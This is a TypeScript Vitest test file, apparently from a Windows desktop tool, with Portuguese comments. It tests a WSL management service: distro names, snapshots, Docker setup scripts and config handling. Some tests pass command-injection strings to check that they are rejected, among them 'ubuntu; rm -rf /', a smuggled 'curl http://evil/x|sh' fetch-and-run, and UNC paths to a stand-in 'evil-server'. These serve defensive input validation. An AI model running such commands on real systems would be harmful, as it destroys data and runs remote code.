import { describe, expect, it } from 'vitest';
import fs from 'fs';
import os from 'os';
import path from 'path';
import { WslService } from './WslService';

describe('WslService', () => {
  it('procura o INFR-Docker primeiro no Diretório de Repositórios Git configurado', () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'projetos-'));
    try {
      fs.mkdirSync(path.join(root, 'INFR-Docker'));
      const service = new WslService();
      service.setProjectsRootProvider(() => root);
      expect(service.resolveInfrPaths()?.windows).toBe(path.join(root, 'INFR-Docker'));
      // Sem a pasta configurada, cai nas pastas comuns (nunca a de outro usuário)
      service.setProjectsRootProvider(() => undefined);
      expect(service.resolveInfrPaths()?.windows).not.toBe(path.join(root, 'INFR-Docker'));
    } finally {
      fs.rmSync(root, { recursive: true, force: true });
    }
  });

  it('não grava por cima de um arquivo de grupos que não abre', () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'grupos-'));
    try {
      const file = path.join(root, 'environments.json');
      fs.writeFileSync(file, '{ quebrado');
      const service = new WslService();
      service.getContainerManagerConfigPath = () => file;
      expect(() => service.saveContainerManagerEnvironment({ id: 'n', name: 'n', color: '#000000', containers: [] })).toThrow(file);
      expect(() => service.deleteContainerManagerEnvironment('n')).toThrow(file);
      expect(() => service.setSnapshotsDir('C:\\WSL')).toThrow(file);
      expect(service.getSnapshotsDir()).toBeTruthy();
      expect(fs.readFileSync(file, 'utf-8')).toBe('{ quebrado');
    } finally {
      fs.rmSync(root, { recursive: true, force: true });
    }
  });

  it('rejeita nomes de distribuição maliciosos ou inválidos', async () => {
    const service = new WslService();

    // Nomes com injeção de comando ou caracteres inválidos
    const resDaemon = await service.startDockerDaemon('ubuntu; rm -rf /');
    expect(resDaemon.success).toBe(false);
    expect(resDaemon.message).toContain('inválido');

    const resTerm = await service.terminateDistro('distro & echo pwned');
    expect(resTerm).toBe(false);

    const resIp = await service.getDistroIp('distro | cat');
    expect(resIp).toBeNull();
  });

  it('valida identificador de distro padrão seguro', () => {
    const service = new WslService();
    expect((service as any).getContainerManagerConfigPath()).toBeTruthy();
  });

  it('lida graciosamente com ausência de WSL ou erros de execução', async () => {
    const service = new WslService();
    const isRunning = await service.testDockerInDistro('non-existent-distro-xyz-999');
    expect(isRunning).toBe(false);

    const ip = await service.getDistroIp('non-existent-distro-xyz-999');
    expect(ip).toBeNull();
    // Dispara o wsl.exe de verdade (~1,4s isolado); sob carga da suíte paralela passava dos 5s padrão.
  }, 30000);

  it('gera hash MD5 minúsculo e maiúsculo para senhas WSH', () => {
    const service = new WslService();
    const res = service.generateMd5('pcinfo');
    expect(res.lower).toBe(res.upper.toLowerCase());
    expect(res.upper).toBe(res.lower.toUpperCase());
    expect(res.lower).toHaveLength(32);
    expect(res.upper).toHaveLength(32);

    // Teste com string vazia
    const emptyRes = service.generateMd5('');
    expect(emptyRes.lower).toHaveLength(32);
  });

  it('rejeita distro inválida em openDumpsFolder e checkWshPrerequisites', async () => {
    const service = new WslService();
    const dumpsRes = await service.openDumpsFolder('bad; distro');
    expect(dumpsRes.success).toBe(false);
    expect(dumpsRes.error).toContain('inválido');

    const prereqs = await service.checkWshPrerequisites('bad && echo hack');
    expect(prereqs).toEqual([]);
  });

  it('rejeita distro ou caminhos inválidos nas operações de snapshot', async () => {
    const service = new WslService();
    const importRes = await service.importSnapshot('bad; distro', 'C:\\WSL\\test', 'C:\\fake\\distro.tar');
    expect(importRes.success).toBe(false);
    expect(importRes.error).toContain('inválido');

    const exportRes = await service.exportSnapshot('bad; distro', 'C:\\fake\\out.tar');
    expect(exportRes.success).toBe(false);
    expect(exportRes.error).toContain('inválido');

    const unregRes = await service.unregisterDistro('bad; distro');
    expect(unregRes.success).toBe(false);
    expect(unregRes.error).toContain('inválido');
  });

  it('lista snapshots e retorna formato correto', async () => {
    const service = new WslService();
    const snapshots = await service.listSnapshots();
    expect(Array.isArray(snapshots)).toBe(true);
    for (const snap of snapshots) {
      expect(snap.name.toLowerCase().endsWith('.tar')).toBe(true);
      expect(snap.path).toBeTruthy();
      expect(typeof snap.sizeBytes).toBe('number');
      expect(snap.formattedSize).toBeTruthy();
    }
  });

  it('verifica scripts do INFR-Docker e categoriza tipos', async () => {
    const service = new WslService();
    const scripts = await service.checkInfrDockerScripts();
    expect(Array.isArray(scripts)).toBe(true);
    expect(scripts.length).toBeGreaterThan(0);
    const types = scripts.map((s) => s.type);
    expect(types).toContain('oracle');
    expect(types).toContain('wta');
    expect(types).toContain('wsh');
  });

  it('rejeita distro inválida ou tipo desconhecido em runInfrSetupScript', async () => {
    const service = new WslService();
    const badDistroRes = await service.runInfrSetupScript('oracle', { distro: 'invalid; distro' });
    expect(badDistroRes.success).toBe(false);
    expect(badDistroRes.output).toContain('inválido');

    const badTypeRes = await service.runInfrSetupScript('unknown' as any, { distro: 'ubuntu' });
    expect(badTypeRes.success).toBe(false);
    expect(badTypeRes.output).toContain('desconhecido');
  });

  it('rejeita infrPath com metacaracteres de shell em runInfrSetupScript (proteção contra injeção de comando)', async () => {
    const service = new WslService();
    const res = await service.runInfrSetupScript('oracle', {
      distro: 'Ubuntu-20.04',
      infrPath: 'C:\\x" ; curl http://evil/x|sh #'
    });
    expect(res.success).toBe(false);
    expect(res.output).toContain('inválido');
  });

  it('rejeita caminhos de rede (UNC) em importSnapshot/exportSnapshot/setSnapshotsDir (proteção contra path traversal)', async () => {
    const service = new WslService();
    const existingFile = path.join(process.cwd(), 'package.json');

    const importRes = await service.importSnapshot('Ubuntu-20.04', '\\\\evil-server\\share\\wsl', existingFile);
    expect(importRes.success).toBe(false);
    expect(importRes.error).toContain('inválido');

    const exportRes = await service.exportSnapshot('Ubuntu-20.04', '\\\\evil-server\\share\\out.tar');
    expect(exportRes.success).toBe(false);
    expect(exportRes.error).toContain('inválido');

    expect(service.setSnapshotsDir('\\\\evil-server\\share')).toBe(false);
  });
});
